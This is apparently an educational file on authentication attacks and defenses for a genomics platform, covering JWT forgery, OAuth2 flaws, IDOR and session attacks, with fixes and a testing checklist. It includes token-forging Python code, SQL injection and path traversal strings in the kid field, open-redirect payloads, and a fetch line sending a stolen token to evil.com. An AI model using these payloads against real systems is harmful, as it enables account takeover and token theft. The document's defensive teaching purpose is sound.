# Auth Attack Surface — Attacks and Defenses

> **The goal of this file:** Not to teach you to attack systems, but to teach you to think like an attacker while designing yours. Every defense in this file exists because the attack was used in real breaches. Understanding the attack mechanism is the only way to understand why the defense works.

---

## JWT Attacks

### 1. Algorithm None Attack

**Mechanism:**
```python
# Attacker crafts:
import base64, json

header = base64.urlsafe_b64encode(
    json.dumps({"alg": "none", "typ": "JWT"}).encode()
).rstrip(b'=').decode()

payload = base64.urlsafe_b64encode(
    json.dumps({
        "sub": "attacker-id",
        "roles": ["admin", "researcher"],
        "irb_approved": "true",
        "institution": "mit",
        "exp": 9999999999
    }).encode()
).rstrip(b'=').decode()

forged_token = f"{header}.{payload}."  # Empty signature — "none" alg
```

**Why it worked historically:** Libraries accepted whatever algorithm the token header claimed. If `alg=none` → skip verification. Pre-2015 libraries commonly had this bug.

**Defense:**
```python
# Never do this:
jwt.decode(token, key, algorithms=["RS256", "none"])

# Do this:
ALLOWED_ALGORITHMS = ["RS256"]  # Explicit whitelist, never includes "none"
alg = jwt.get_unverified_header(token)["alg"]
if alg not in ALLOWED_ALGORITHMS:
    raise ValueError(f"Rejected: {alg}")
jwt.decode(token, key, algorithms=ALLOWED_ALGORITHMS)
```

---

### 2. Algorithm Confusion (RS256 → HS256)

**Mechanism:** If the server accepts both RS256 (asymmetric) and HS256 (symmetric), an attacker can switch the algorithm header to HS256 and sign with the server's *public key* as the HMAC secret.

```python
# Keycloak's public key is publicly available at the JWKS endpoint
# Attacker fetches it:
jwks = requests.get("https://keycloak/realms/biovault/protocol/openid-connect/certs")
public_key_pem = jwks_to_pem(jwks.json()["keys"][0])  # This is PUBLIC — attacker has it

# Attacker creates token:
import hmac, hashlib

header = base64url({"alg": "HS256"})  # Changed from RS256
payload = base64url({"sub": "attacker", "roles": ["admin"]})
message = f"{header}.{payload}"

# Sign with public key as if it were the HMAC secret
signature = hmac.new(public_key_pem, message.encode(), hashlib.sha256).digest()
token = f"{message}.{base64url(signature)}"

# Server code (VULNERABLE):
def verify_token(token):
    header = get_header(token)
    if header["alg"] == "HS256":
        # Uses stored public key as HMAC secret — same as what attacker used
        return jwt.decode(token, rsa_public_key_bytes, algorithms=["HS256"])
    elif header["alg"] == "RS256":
        return jwt.decode(token, rsa_public_key, algorithms=["RS256"])
# → Attacker's token passes verification
```

**Defense:**
```python
# Pin algorithm — never switch based on what the token claims
# Determine expected algorithm from client configuration, not the token
CLIENT_ALGORITHM_MAP = {
    "biovault-frontend": "RS256",
    "genomics-pipeline": "RS256",
}

def verify_token(token: str, client_id: str) -> dict:
    expected_alg = CLIENT_ALGORITHM_MAP.get(client_id, "RS256")
    actual_alg = jwt.get_unverified_header(token)["alg"]
    if actual_alg != expected_alg:
        raise ValueError(f"Algorithm mismatch: expected {expected_alg}, got {actual_alg}")
    return jwt.decode(token, rsa_public_key, algorithms=[expected_alg])
```

---

### 3. `kid` SQL Injection / Path Traversal

**Mechanism:** If `kid` is used in a database query or file path without sanitization:

```python
# VULNERABLE:
def get_key_by_kid(kid: str):
    result = db.execute(f"SELECT key FROM keys WHERE id='{kid}'")
    # Or:
    key = open(f"/keys/{kid}.pem").read()
```

```
Attacker crafts: kid = "' OR '1'='1" → SQL injection
Or:              kid = "../../etc/passwd" → path traversal
Or:              kid = "../../tmp/attacker-controlled" → use attacker's key
```

**Defense:**
```python
# Validate kid format before use
import re

def validate_kid(kid: str) -> str:
    # kid should be a simple identifier — letters, numbers, colon, hyphen only
    if not re.match(r'^[a-zA-Z0-9:_-]{1,64}$', kid):
        raise ValueError(f"Invalid kid format: {kid}")
    return kid

# Use parameterized queries
key = db.execute("SELECT key FROM keys WHERE id = %s", (validated_kid,))
```

---

### 4. `aud` Claim Bypass

**Mechanism:** Token issued for Service A used against Service B when Service B doesn't check `aud`.

```
Attack: Attacker is a legitimate user of Service A.
  They get a valid token: {"aud": "service-a", "roles": ["researcher"]}
  Service B doesn't check aud → accepts the token
  Attacker accesses Service B with Service A's token
```

**Real-world impact:** In a microservices architecture, every service that doesn't check `aud` accepts tokens meant for any other service. A compromised low-privilege service's tokens work on high-privilege services.

**Defense:**
```python
# Each service must specify its own expected audience
BIOVAULT_API_AUDIENCE = "biovault-api"

jwt.decode(
    token,
    key,
    algorithms=["RS256"],
    audience=BIOVAULT_API_AUDIENCE,  # Validates aud claim matches
    issuer=EXPECTED_ISSUER,
)
```

---

## OAuth2 Attacks

### 5. Authorization Code Interception

**Mechanism:** Without PKCE, on a shared device:
```
1. Malicious app registers same redirect URI (custom scheme: myapp://callback)
2. OS delivers auth code redirect to malicious app
3. Malicious app exchanges code for tokens (no client secret for public clients)
```

**Defense:** PKCE (see file 05). The code is useless without the `code_verifier` that only the legitimate app generated.

---

### 6. CSRF on Authorization (State Attack)

**Mechanism:** Without `state` parameter:
```
1. Attacker initiates OAuth2 flow → gets authorization URL
2. Attacker tricks victim into clicking the callback URL (with attacker's code)
   Tricks: phishing email, XSS on the app
3. App exchanges attacker's code → creates session LINKED TO ATTACKER'S ACCOUNT
   (the victim is now logged in as the attacker — useful for account linking attacks)
```

**Real-world use case:** OAuth2 CSRF is used to link a victim's account to attacker-controlled credentials. Then the attacker logs in with their own credentials to access the victim's account.

**Defense:**
```python
# Before redirect:
state = secrets.token_urlsafe(32)
session["oauth_state"] = state  # Stored server-side, bound to user's session

# In callback:
received_state = request.query_params.get("state")
expected_state = session.pop("oauth_state", None)
if not received_state or received_state != expected_state:
    raise HTTPException(400, "Invalid state — CSRF detected")
```

---

### 7. Open Redirect via redirect_uri

**Mechanism:** If redirect_uri is not strictly validated:
```
Legitimate: redirect_uri=https://app.biovault.io/callback

Attacks:
  redirect_uri=https://app.biovault.io/callback?next=https://evil.com
  redirect_uri=https://app.biovault.io%40evil.com/callback
  redirect_uri=https://app.biovault.io.evil.com/callback (subdomain)
  redirect_uri=https://app.biovault.io/callback/../../../evil-path
```

If Keycloak accepts any of these: auth code (and potentially tokens) delivered to attacker's server.

**Defense:**
```python
# In Keycloak client config:
# Valid Redirect URIs: EXACT match only
# https://app.biovault.io/callback
# NOT: https://app.biovault.io/*
# NOT: *

# Additional defense in your callback handler:
ALLOWED_REDIRECT_URIS = {"https://app.biovault.io/callback"}

def validate_redirect_uri(uri: str):
    if uri not in ALLOWED_REDIRECT_URIS:
        raise ValueError(f"Unauthorized redirect_uri: {uri}")
```

---

### 8. Token in URL / Logs

**Mechanism:**
```
1. Developer implements: GET /api/data?token=eyJ...
2. nginx access log: "GET /api/data?token=eyJhbGciOiJSUzI1NiJ9.eyJzdWIiOiJhbGljZSJ9..." 
3. Browser history: URL with token is stored
4. Referer header: if user navigates from page with token in URL, 
   next site receives the token in Referer header
5. Analytics/CDN: URL logged by third-party systems
```

**Defense:**
```python
# Never put tokens in URLs. Always use:
# Authorization: Bearer {token}  (header)
# httpOnly cookie  (cookie — JS can't read it)

# Configure nginx to mask auth headers in logs:
log_format main '$remote_addr - [$time_local] "$request_method $uri" '
                '$status $body_bytes_sent "$http_referer"';
# Note: $request (full URL + query) replaced with $request_method $uri (no query string)
# Or use: set $sanitized_request ... with lua to mask header values
```

---

## API Authorization Attacks

### 9. BOLA / IDOR (Broken Object Level Authorization)

OWASP API Security Top 10 #1. The most common API vulnerability.

**Mechanism:**
```python
# VULNERABLE endpoint — no resource ownership check
@app.get("/genomes/{genome_id}")
async def get_genome(genome_id: str, user: TokenData = Depends(get_current_user)):
    return await db.get_genome(genome_id)  # Any authenticated user can read any genome!

# Attack:
GET /genomes/seq-alice-001     # Alice's genome
GET /genomes/seq-alice-002     # Different patient's genome
GET /genomes/seq-abc-999       # Enumerate and access all genomes
```

**Defense:**
```python
@app.get("/genomes/{genome_id}")
async def get_genome(genome_id: str, user: TokenData = Depends(get_current_user)):
    genome = await db.get_genome(genome_id)
    if not genome:
        raise HTTPException(404)  # Don't reveal existence

    # Resource ownership check — always
    if genome.patient_id != user.sub:
        # Check consent — did the patient grant this user access?
        if not await has_research_consent(user.sub, genome_id):
            raise HTTPException(404)  # Use 404 not 403 to not reveal existence

    return genome
```

**Why 404 instead of 403:** Returning 403 reveals that the resource exists. An attacker can enumerate IDs and find which ones exist by looking for 403 vs 404. Return 404 for both "doesn't exist" and "exists but you can't see it" to prevent information leakage.

---

### 10. Broken Function Level Authorization

**Mechanism:** Regular users can call administrative endpoints.

```python
# VULNERABLE: endpoint exists, no role check
@app.delete("/admin/users/{user_id}")
async def delete_user(user_id: str, user: TokenData = Depends(get_current_user)):
    # Any authenticated user can delete any user!
    await db.delete_user(user_id)

# Attack: any logged-in user calls DELETE /admin/users/some-id
```

**Defense:**
```python
@app.delete("/admin/users/{user_id}")
async def delete_user(
    user_id: str,
    admin: TokenData = Depends(require_role("institution-admin"))
):
    await db.delete_user(user_id)
```

**Test this:** After implementing a role check, test that non-admin tokens actually get 403. Many developers add the check but leave a bug that makes it always pass.

---

### 11. Mass Assignment / Over-Posting

**Mechanism:** API accepts more fields than intended — attacker injects sensitive fields.

```python
# VULNERABLE: directly creates from request body
@app.post("/researchers")
async def create_researcher(data: dict, admin: TokenData = Depends(get_current_user)):
    await db.create_user(**data)
    # Attacker sends: {"name": "attacker", "irb_approved": true, "role": "admin"}
```

**Defense:**
```python
from pydantic import BaseModel

class CreateResearcherRequest(BaseModel):
    name: str
    email: str
    institution: str
    # irb_approved and role NOT here — only set via admin actions
    # Pydantic ignores extra fields by default

@app.post("/researchers")
async def create_researcher(
    data: CreateResearcherRequest,
    admin: TokenData = Depends(require_role("institution-admin"))
):
    await db.create_user(name=data.name, email=data.email, institution=data.institution)
```

---

## Session Attacks

### 12. Session Fixation

**Mechanism:**
```
1. Attacker obtains a pre-auth session ID (before login)
2. Attacker tricks victim into using that session ID (cookie injection, URL)
3. Victim logs in — session is now authenticated
4. Attacker uses the same session ID → logged in as victim
```

**Defense:**
```python
# Always create a NEW session after successful authentication
@app.get("/callback")
async def callback(request: Request):
    # ... exchange code for tokens ...

    # Invalidate old session — create fresh one
    old_data = dict(request.session)
    await request.session.clear()  # Invalidate old session ID
    # Session library creates new session ID automatically

    # Restore only safe data
    request.session["user"] = {"sub": user_sub, "email": email}
```

---

## Token Theft Scenarios

### 13. XSS → Token Theft from localStorage

```javascript
// If token stored in localStorage and XSS is possible:
// Attacker injects script:
fetch("https://evil.com/steal?token=" + localStorage.getItem("access_token"))
```

**Defense hierarchy:**
1. **Don't store in localStorage** — use httpOnly cookies (JS can't read them)
2. If you must use memory/sessionStorage: implement strict CSP to prevent XSS injection
3. Short token lifetime: even if stolen, 5-minute tokens limit the damage window
4. Refresh token in httpOnly cookie: even if access token stolen, attacker can't get new tokens

---

## Security Testing Checklist

Use this when reviewing any auth implementation:

```
JWT:
  □ Test alg:none — does the server accept unsigned tokens?
  □ Test RS256→HS256 confusion — does the server check alg before choosing key?
  □ Test expired token — does the server reject exp in the past?
  □ Test wrong aud — send token for a different client, is it rejected?
  □ Test wrong iss — does the server check the issuer?
  □ Test token replay — use the same jti twice, is the second rejected?

OAuth2:
  □ Remove state parameter — does the callback still work? (CSRF)
  □ Modify redirect_uri — can you redirect to a different domain?
  □ Remove code_challenge — is PKCE enforced (for public clients)?
  □ Use implicit flow — is it disabled?
  □ Use ROPC — is it disabled?

API:
  □ IDOR test: can user A access user B's resources by changing the ID?
  □ Privilege escalation: can a researcher call admin endpoints?
  □ Mass assignment: can you set irb_approved=true in a POST body?
  □ Token scope: does the API verify the token was issued for IT specifically (aud)?
  □ Role in URL: if a role is passed as a query param, does the API ignore it and use the JWT?

Keycloak Config:
  □ Is ROPC (Direct Grant) disabled?
  □ Is Implicit flow disabled?
  □ Are redirect URIs exact match (no wildcards)?
  □ Is brute force protection enabled?
  □ Is the admin realm separate from the application realm?
  □ Are tokens properly short-lived (access ≤15min)?
  □ Is refresh token rotation enabled?
```

---

## Production Hardening: FastAPI Security Middleware

```python
from fastapi import FastAPI, Request, Response
from fastapi.middleware.cors import CORSMiddleware
import re

app = FastAPI()

# Strict CORS
app.add_middleware(
    CORSMiddleware,
    allow_origins=["https://app.biovault.io"],  # Exact domains, never *
    allow_methods=["GET", "POST", "PUT", "DELETE"],
    allow_headers=["Authorization", "Content-Type"],
    allow_credentials=True,
)

@app.middleware("http")
async def security_headers(request: Request, call_next) -> Response:
    response = await call_next(request)
    # Prevent token leakage via Referer
    response.headers["Referrer-Policy"] = "strict-origin-when-cross-origin"
    # Prevent XSS
    response.headers["X-Content-Type-Options"] = "nosniff"
    response.headers["X-Frame-Options"] = "DENY"
    response.headers["Content-Security-Policy"] = (
        "default-src 'self'; "
        "script-src 'self'; "
        "style-src 'self' 'unsafe-inline'; "
        "img-src 'self' data:; "
        "connect-src 'self' https://keycloak.biovault.io"
    )
    # Force HTTPS
    response.headers["Strict-Transport-Security"] = "max-age=31536000; includeSubDomains"
    return response

@app.middleware("http")
async def audit_log_middleware(request: Request, call_next) -> Response:
    """Log every request with auth context — never log the token itself."""
    response = await call_next(request)

    auth_header = request.headers.get("Authorization", "")
    user_sub = "anonymous"
    if auth_header.startswith("Bearer "):
        try:
            token = auth_header[7:]
            # Decode WITHOUT validation just for logging context
            payload = jwt.get_unverified_claims(token)
            user_sub = payload.get("sub", "unknown")
        except Exception:
            pass

    import logging
    logger = logging.getLogger("audit")
    logger.info(
        "api_request",
        extra={
            "user_sub": user_sub,
            "method": request.method,
            "path": str(request.url.path),  # No query string (might contain sensitive data)
            "status": response.status_code,
            "ip": request.client.host if request.client else "unknown",
        }
    )
    return response
```

---

## Check Your Understanding

1. An attacker has a valid JWT for your API with `roles: ["researcher"]`. They decode the payload (base64url), change it to `roles: ["admin"]`, re-encode it, and send it. Does this work? Walk through exactly what happens during validation.
2. Describe the algorithm confusion attack (RS256 → HS256) in one paragraph. Why does it work, and why does checking `alg` against an explicit whitelist prevent it?
3. Your API returns `403 Forbidden` for resources the user doesn't own. An attacker uses this to enumerate genome IDs (403 = exists but I can't access it, 404 = doesn't exist). How do you fix this? Is there any downside?
4. Write a test case (pytest) that verifies your `GET /genomes/{id}` endpoint returns 404 (not 403 or 200) when a researcher calls it with another patient's genome ID.
5. Your colleague says "we don't need PKCE because our frontend has a backend server that does the token exchange." Is this reasoning correct? Under what conditions would PKCE still be beneficial?
